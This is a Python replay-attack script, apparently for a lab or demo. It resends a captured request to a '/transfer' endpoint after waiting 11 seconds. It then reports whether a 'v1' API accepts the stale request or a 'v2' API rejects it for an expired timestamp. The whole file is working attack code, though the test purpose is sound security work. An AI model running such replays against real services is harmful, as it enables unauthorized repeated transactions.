#!/usr/bin/env python3
"""
Replay Attack Script
Attempts to replay a captured request after the timestamp expires.
"""
import argparse
import json
import requests
import sys
import time

def run_replay_attack(target_url: str, token: str, payload_str: str, headers_str: str):
    """
    Execute replay attack: Wait for timestamp to expire, then resend request.
    V1 should accept. V2 should reject with 403.
    """
    try:
        # Parse payload and headers
        payload = json.loads(payload_str) if payload_str else {}
        original_headers = json.loads(headers_str) if headers_str else {}
        
        # Determine API version
        api_version = "v1" if "/v1/" in target_url else "v2"
        
        url = f"{target_url}/transfer"
        
        # Prepare headers
        if api_version == "v1":
            headers = {}
        else:
            headers = {
                "Authorization": f"Bearer {token}",
                "X-Timestamp": original_headers.get("X-Timestamp", "")
            }
        
        # Get original timestamp
        original_timestamp = original_headers.get("X-Timestamp", "N/A")
        
        print(f"Waiting 11 seconds for timestamp to expire...", file=sys.stderr)
        time.sleep(11)
        
        # Attempt to replay the request with the OLD timestamp
        response = requests.post(url, json=payload, headers=headers, timeout=60)
        
        # Analyze results
        if response.status_code == 200:
            return {
                "success": True,
                "message": "🚨 REPLAY ATTACK SUCCESSFUL! Request accepted despite expired timestamp.",
                "details": {
                    "original_timestamp": original_timestamp,
                    "age_seconds": "11+",
                    "status_code": response.status_code,
                    "response": response.json(),
                    "vulnerability": "No timestamp verification",
                    "severity": "HIGH"
                }
            }
        elif response.status_code == 403:
            return {
                "success": False,
                "message": "✅ REPLAY ATTACK BLOCKED! Request rejected due to expired timestamp.",
                "details": {
                    "original_timestamp": original_timestamp,
                    "status_code": response.status_code,
                    "response": response.text,
                    "protection": "Timestamp verification (max 10s)"
                }
            }
        elif response.status_code == 400:
            return {
                "success": False,
                "message": "✅ REPLAY ATTACK BLOCKED! Invalid timestamp format.",
                "details": {
                    "status_code": response.status_code,
                    "response": response.text
                }
            }
        else:
            return {
                "success": False,
                "message": f"Attack failed with status {response.status_code}",
                "details": {
                    "status_code": response.status_code,
                    "response": response.text
                }
            }
    
    except requests.exceptions.RequestException as e:
        return {
            "success": False,
            "message": f"Network error: {str(e)}",
            "details": {"error": str(e)}
        }
    except Exception as e:
        return {
            "success": False,
            "message": f"Attack execution failed: {str(e)}",
            "details": {"error": str(e)}
        }

def main():
    parser = argparse.ArgumentParser(description="Replay Attack Simulation")
    parser.add_argument("--target", required=True, help="Target API URL (e.g., http://localhost:8000/v1)")
    parser.add_argument("--token", required=True, help="Authentication token")
    parser.add_argument("--payload", required=True, help="Original request payload (JSON string)")
    parser.add_argument("--headers", default="{}", help="Original request headers (JSON string)")
    
    args = parser.parse_args()
    
    result = run_replay_attack(args.target, args.token, args.payload, args.headers)
    print(json.dumps(result, indent=2))
    
    sys.exit(0 if result["success"] else 1)

if __name__ == "__main__":
    main()
